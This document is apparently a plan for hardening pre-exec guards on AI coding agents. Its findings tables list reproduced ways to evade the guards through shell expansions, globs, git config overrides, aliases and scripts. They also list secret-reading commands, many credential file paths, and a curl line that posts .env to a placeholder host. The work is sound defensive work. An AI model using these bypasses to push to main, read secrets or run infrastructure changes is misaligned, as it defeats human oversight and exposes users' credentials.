# Plan: harden the guards

Goal: close the guard bypasses a review reproduced, state what the guards defend against, and make the kit learn from each miss.

Every finding below was reproduced with the committed guards at `6816857` by running the three hook entry points on the command. Nothing here is from memory. Each fix PR adds the failing case first, then the fix.

## Threat model

### Defends against

- An agent that makes a mistake: a wrong branch name, a script that reads `.env`, a `terraform apply` typed from habit.
- An agent steered by prompt injection in a page, file or tool result. The injected text asks for an ordinary-looking command, not for an evasion.

### Does not defend against

- A determined local attacker or an agent built to evade the guards. The guards read command text before it runs. Any program that builds a command at run time defeats that.
- A harmful action the guards do not name: other deploy tools, other cloud APIs, `curl` to a service.
- Anything a tool does that bypasses the hook: `Monitor`, `PowerShell`, `LSP`, and MCP servers that read local files (see [machine safeguards](../machine-safeguards.md#what-each-guard-sees)).

### Controls the guards do not replace

- GitHub branch protection or a ruleset on the default branch is the real control for pushes. The guard stops the mistake early and explains it.
- A read-only cloud identity for agents is the real control for infrastructure changes.
- Keeping secrets out of the working directory is the real control for secret reads.

### Rules the guards keep

- Fail closed. A command the guard cannot read, or a guard that errors, blocks, and the message names the next step.
- A guard may block a safe command that looks unsafe. It may not allow an unsafe command because the text looks safe.
- A name an expansion builds is unknown. The guard blocks it where the unknown name decides the outcome.

### Classes of fix

Each finding below has one class.

| Class | Meaning |
|---|---|
| parse | Better reading of the command text fixes it. |
| mechanism | The text cannot decide it. Something else must: the file system, git config, or git itself. |
| policy | The guard does not cover it today, and the owner decides whether it should. |
| limit | A pre-exec hook cannot fix it. The threat model records it as accepted. |

## Findings

Severity is the harm if an agent does it by mistake: high is a push to the default branch, a secret read or a state change; medium needs an unusual command; low is rare.

### `no-main-push`

| ID | Command | Class | Severity | Fix | Test |
|---|---|---|---|---|---|
| MP1 | `g=git; $g push origin main` | parse | high | A command word that starts with `$` may be git, as a substitution already does. A push after it is judged. | `GIT_FORM_PUSHES` |
| MP2 | `git push origin $(echo main)`, `` `echo main` ``, `"$(echo main)"`, `${B:-main}`, `$BRANCH`, `X=main; git push origin $X`, `git push $(git remote get-url origin) main` | parse, mechanism | high | An expansion in a remote or refspec word is unknown, so the guard blocks and says to write the branch literally or push `HEAD`. Decision D1. | `UNKNOWN_PUSH_TARGETS` |
| MP3 | `git push origin {main,x}`, `mai{n,}` | parse | high | Brace expansion is textual. The guard counts a brace word with `,` or `..` as an expansion. | `UNKNOWN_PUSH_TARGETS` |
| MP4 | `git push origin HEAD:heads/main` | parse | high | Git matches a short destination to a remote ref by suffix, and this updated `main` in a local bare repo. Strip a leading `heads/` as well as `refs/heads/`. | `SHORT_REF_PUSHES` |
| MP5 | `git -c remote.origin.push=refs/heads/feat:refs/heads/main push origin`, `git -c push.default=matching push`, `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.push GIT_CONFIG_VALUE_0=HEAD:main git push origin` | parse | high | Apply `-c` and `GIT_CONFIG_*` settings over the repo config before judging. | `GIT_FORM_PUSHES` |
| MP6 | `git checkout main && git push`, `git switch main; git push origin HEAD` | parse | high | Track a branch change earlier in the same command line as the current branch. | `GIT_FORM_PUSHES` |
| MP7 | `git -c alias.p='push origin main' p`, `git config alias.p …` then `git p` | parse, mechanism | medium | Resolve a subcommand through `alias.*` in the config and in `-c`. A `!` alias is judged as shell. | `GIT_FORM_PUSHES` |
| MP8 | `git send-pack git@github.com:o/r.git main` | parse | low | Judge `send-pack` like `push`. | `GIT_FORM_PUSHES` |
| MP9 | `printf 'git push origin main' > x.sh; sh x.sh`, `python3 -c "…subprocess.run(['git','push','origin','main'])"`, `make push`, `./push.sh` | mechanism, limit | high | Judge the text of a shell script file when a command runs it and the file exists. Same-line write-then-run, `python -c` and other interpreters are accepted limits. Decision D2. | `docs/threat-model.md` until D2 is decided |
| MP10 | `gh pr review --approve`, REST `…/reviews -f event=APPROVE`, GraphQL `addPullRequestReview` with `APPROVE` | policy | high | `AGENTS.md` says never approve, and no guard enforces it. Block approval. Decision D3. | `AGENT_REVIEW_STEPS` |
| MP11 | `gh pr merge --auto`, GraphQL `enablePullRequestAutoMerge` | policy | high | Block arming auto-merge. Plain `gh pr merge` and `mergePullRequest` stay allowed until D4 is decided. | `AGENT_REVIEW_STEPS` |
| MP12 | `git push --tags`, `git push origin v1`, `gh release create`, REST `git/refs` with `refs/tags/` | policy | medium | `AGENTS.md` says never tag, and no guard enforces it. Decision D5. | none until decided |
| MP13 | `gh secret set`, `gh repo delete`, `gh api -X DELETE repos/o/r`, collaborator and Actions-secret writes | policy | medium | `AGENTS.md` says never change repository settings or secrets. Decision D6. | none until decided |
| MP14 | `git push-to-main` (an external `git-*` program) | limit | low | The guard cannot know what an external subcommand does. | `docs/threat-model.md` |

### `no-secret-read`

| ID | Command | Class | Severity | Fix | Test |
|---|---|---|---|---|---|
| SR1 | `cat ./.en[v]`, `cat .e*`, `cat .e?v`, `cat ~/.a*/credentials` | parse, mechanism | high | Expand a glob word against the file system, as the shell does, and judge each match. A glob with no match reads nothing. | `BUILT_SECRET_READS` |
| SR2 | `cat {.env,x}`, `cat .en{v,}` | parse | high | Expand braces before judging. | `BUILT_SECRET_READS` |
| SR3 | `python -c "open('.env')"`, `node -e "…readFileSync('.env')"`, `ruby -e "File.read('.env')"` | parse, limit | medium | Judge string literals in the code argument of `python`, `node`, `ruby`, `perl` and `php` when they hold a secret name. `'.'+'env'` and `os.environ` stay accepted limits. | `BUILT_SECRET_READS` |
| SR4 | `printenv`, `env`, `set`, `export -p`, `declare -p`, `cat /proc/self/environ`, `dotenv run -- env` | policy | high | An environment dump puts every variable, token included, in the session. Block a dump with no variable named. Decision D7. | `ENVIRONMENT_DUMPS` |
| SR5 | `curl --data-binary @.env x`, `curl -d @.env x`, `gh api x -F body=@.env` | parse | high | Already issue #29: judge the name after `@`. | `BUILT_SECRET_READS` |
| SR6 | `grep -r password .`, `rg --no-ignore password`, `rg -uu password` | mechanism, limit | high | A recursive search reads every file under a directory. Name matching cannot see them. Decision D8. | `docs/threat-model.md` |
| SR7 | `echo $AWS_SECRET_ACCESS_KEY`, `gh auth token`, `aws configure get aws_secret_access_key`, `security find-generic-password -w`, `kubectl get secret x -o yaml` | policy, limit | medium | These print a secret that no file name marks. Decision D9. | none until decided |
| SR8 | `cat ~/.vault-token`, `~/.config/gh/hosts.yml`, `~/.azure/accessTokens.json`, `~/.claude.json`, `~/.codex/auth.json`, `~/.cargo/credentials.toml`, `~/.gem/credentials`, `~/.composer/auth.json`, `~/.s3cfg`, `~/.boto`, `~/.databrickscfg`, `~/.dockercfg`, `~/.heroku/credentials`, `terraform.tfstate` | policy | medium | Add these names to `defaults.toml`. Decision D10. | none until decided |
| SR9 | `pytest -k "reads ~/.aws/credentials"`, `git commit -m "fix: stop reading ~/.aws/credentials"`, `echo "~/.aws/credentials"` | parse | medium | Over-block. Skip the value of an option that carries text: `git commit -m`, `pytest -k` and `-m`, `gh --body` and `--title`. This loosens the guard. Decision D11. | none until decided |
| SR10 | The block message for SR9 names the whole word: `blocked  stop reading ~/.aws/credentials`. | parse | low | Name the path and the matched rule. | `test_guards.py` message case |
| SR11 | `mkdir tests/fixtures/.aws`, `cd tests/fixtures/.aws`, `ls .aws`, `pytest --ignore-glob='.env*'` | parse | low | Over-block. These name a secret folder or pattern and read nothing. Decision D11. | none until decided |
| SR12 | `printf 'cat .env' > x.sh; sh x.sh` | mechanism, limit | high | Same as MP9. | none until decided |

### `no-iac-mutation`

| ID | Command | Class | Severity | Fix | Test |
|---|---|---|---|---|---|
| IA1 | `x=terraform; $x apply`, `"$t" apply`, `` `echo terraform` apply ``, `$(echo terraform) apply` | parse | high | As MP1: a command word built by the shell may be an IaC tool, so a blocked subcommand after it blocks. | `BUILT_IAC_MUTATIONS` |
| IA2 | `echo apply \| xargs terraform`, `xargs -I{} terraform {} <<< apply` | parse | medium | `xargs` adds words to the command. Fail closed as `no-main-push` does for git. | `BUILT_IAC_MUTATIONS` |
| IA3 | `terraform $SUB`, `terraform "$SUB"`, `terraform $(echo apply)`, `terraform ${CMD:-apply}` | parse | medium | An expansion in the subcommand position is unknown, so block. | `BUILT_IAC_MUTATIONS` |
| IA4 | `docker run … hashicorp/terraform:light apply`, `tfenv exec apply` | parse | low | Strip an image tag. Judge `tfenv exec` and `tofuenv exec`. | `BUILT_IAC_MUTATIONS` |
| IA5 | `make apply`, `just apply`, `npm run apply`, `./scripts/apply.sh`, `bash apply.sh` | mechanism, limit | high | Judge the recipe text of a `make` or `just` target and the text of a shell script file, when they exist. `npm run`, other task runners and non-shell scripts are accepted limits. Decision D2. | none until decided |
| IA6 | `python -c "…subprocess.run(['terraform','apply'])"`, `node -e "…execSync('terraform apply')"` | limit | high | A pre-exec hook cannot read what a program runs. | `docs/threat-model.md` |
| IA7 | `alias tf=terraform; tf apply` | parse, limit | low | Track `alias` in the same command line. An alias from the user's shell rc is a limit. | `BUILT_IAC_MUTATIONS` |
| IA8 | `pulumi up`, `cdk deploy`, `kubectl apply`, `helm upgrade`, `aws cloudformation deploy`, `gh workflow run apply.yml`, the Terraform Cloud API | policy | medium | Outside the guard's stated scope of tofu, terraform and terragrunt. Decision D12. | none until decided |

## Does not need a fix

These were probed and the guards already judge them correctly: `git push origin HEAD:main`, `+main`, `--force-with-lease`, `git -C . push`, `HEAD:refs/heads/main`, `:main`, a glob refspec, `--delete`, `env`, `command`, `sudo`, `nohup`, `time`, `sh -c` nesting, `eval`, process substitution, `find -exec`, `gh api` writes to `contents`, `git/refs`, `branches/…/protection`, `merges`, and `graphql` `createCommitOnBranch`. A push of `master` is allowed when origin's default is `main`.

## Pull requests

Each PR is one core change, a draft, in this order. A guard change goes in a PR of its own, as `CONTRIBUTING.md` requires.

1. **Docs: plan and threat model.** This file. PR #41.
2. **Guards: judge pushes by their real destination.** MP2, MP3, MP4. Tightens. PR #43.
3. **Guards: read git's command forms.** MP1, MP5, MP6, MP7, MP8. Tightens. PR #50.
4. **Guards: read secret names the shell builds.** SR1, SR2, SR3, SR5, SR10. Tightens. SR5 closes #29. PR #52.
5. **Guards: stop IaC commands the shell builds.** IA1 to IA4, IA7. Tightens. PR #55.
6. **Guards: judge a script a command runs.** MP9, SR12, IA5. Tightens. Needs D2. Not started.
7. **Guards: block approval and auto-merge.** MP10, MP11. Tightens. Needs D3. PR #60.
8. **Guards: block environment dumps.** SR4. Tightens. Needs D7. PR #63.
9. **Guards: name more secret files.** SR8. Tightens. Needs D10. Not started.
10. **Guards: allow text that only names a secret.** SR9, SR11. Loosens. Needs D11. Not started.
11. **Docs: threat model.** The threat model above, plus every accepted limit, in `docs/threat-model.md`. PR #65.
12. **ADR: the shell parser.** `docs/decisions/0001-shell-parser.md`. Needs D13. PR #48.
13. **Learning: turn a miss into a case.** One command that appends a case, an opt-in count-only log, and a summary command. PR #61 has the command; the log is not built.
14. **DX: first-run fixes.** From the install and daily-use audit. PRs #53, #56 and #58.

A PR that needs a decision stays a draft until the owner answers.

## Decisions for the owner

| ID | Question | Recommendation |
|---|---|---|
| D1 | Block a push whose remote or refspec an expansion builds, such as `git push origin "$BRANCH"`? It blocks safe scripts, and the message says to push `HEAD`. | Block. |
| D2 | Judge the text of a shell script file or a `make` or `just` recipe when a command runs it? | Yes for shell scripts and recipes; accept interpreters. |
| D3 | Block PR approval by an agent, as `AGENTS.md` already says? | Block. |
| D4 | Block plain `gh pr merge` and `mergePullRequest` too, or only arming auto-merge? | Only auto-merge now; the owner merges. |
| D5 | Block tag pushes and release creation, as `AGENTS.md` says? | Block. |
| D6 | Block repository-settings and secret writes through `gh`, as `AGENTS.md` says? | Block `gh secret`, `gh repo delete`, `archive` and `edit`, and DELETE on a repo. |
| D7 | Block an environment dump with no variable named? | Block. |
| D8 | Walk directories a recursive search names, and block when one holds a secret file? It costs time on large trees. | Accept the limit. Rely on keeping secrets out of the repo. |
| D9 | Block commands that print a credential with no file name? | Accept the limit. No name list is complete. |
| D10 | Add the names in SR8 to `defaults.toml`? | Add all except `terraform.tfstate`, which the owner may read for debugging. |
| D11 | Allow the value of a text option and a bare folder name that is not read? | Allow `git commit -m`, `pytest -k`, `-m` and `gh --body` and `--title`. Keep blocking the rest. |
| D12 | Extend `no-iac-mutation` to other deploy tools? | No. Name them in the threat model as out of scope. |
| D13 | Replace `shellscan.py` with a parsing package? | See the ADR; the evidence there says no. |

## Checks that prove it

- `just check` passes on each PR, with the new cases in `guards/tests/cases.py`.
- Each case in a finding row fails before its fix and passes after, shown by the test-first commit.
- The probe set that found these findings runs clean except for the accepted limits, which the threat model lists.
